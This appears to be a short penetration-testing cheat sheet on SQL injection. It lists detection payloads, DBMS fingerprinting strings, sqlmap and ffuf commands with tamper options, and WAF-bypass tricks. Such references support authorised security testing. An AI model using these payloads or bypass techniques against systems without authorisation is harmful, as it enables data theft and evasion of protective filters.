# sqli — Reference: payloads, tools, WAF bypass

Load on demand. OWASP A05:2025 Injection (was A03:2021), WSTG INPV, CWE-89.

## Detection payloads (per param, URL-encoded)

```
'           "           \           ')
' OR '1'='1'          ' AND '1'='1'        (boolean pair)
' UNION SELECT NULL--                      (column count via ORDER BY 1..n)
' AND SLEEP(5)--       (time-blind; conditional: ' AND IF(1=1,SLEEP(5),0)--)
```

## DBMS fingerprints

- MySQL: `@@version`, comments `#` / `-- `; BENCHMARK()
- PostgreSQL: `version()`; `'; SELECT pg_sleep(5)--`
- MSSQL: `@@version`; `WAITFOR DELAY '0:0:5'`
- Oracle: `FROM dual`; errors differ

## Tools

| Tool | Role | Usage |
|---|---|---|
| sqlmap | Automation AFTER manual confirm | `sqlmap -r req.txt --technique=BT --dbs --batch --threads=3`; tampers: `--tamper=space2comment,between,randomcase` |
| ghauri | sqlmap alternative (faster on some DBs) | github.com/r0oth3x49/ghauri |
| Burp Collaborator | OOB channel for blind/OOB SQLi | professional; or interactsh (self-hosted) |
| ffuf | Parameter fuzzing with payload wordlists | `ffuf -u 'https://app.t.com/s?q=FUZZ' -w sqli-payloads.txt -mr 'SQL syntax'` |

## WAF bypass techniques

- Inline comments `/**/` instead of space: `UNION/**/SELECT`
- Case randomization: `UnIoN SeLeCt`
- Double URL-encoding for WAFs that decode once
- `AND` → `&&`, space → `%09`/`+`
- Chunked encoding / HTTP parameter pollution (duplicate param: first benign, second malicious)

## Severity hints

Read-only blind SQLi with data access = High/Critical; error-based with version leak = Medium+; stacked queries = Critical but avoid testing destructively.

## Best-in-field reading

See `../../RESOURCES.md` (injection section).
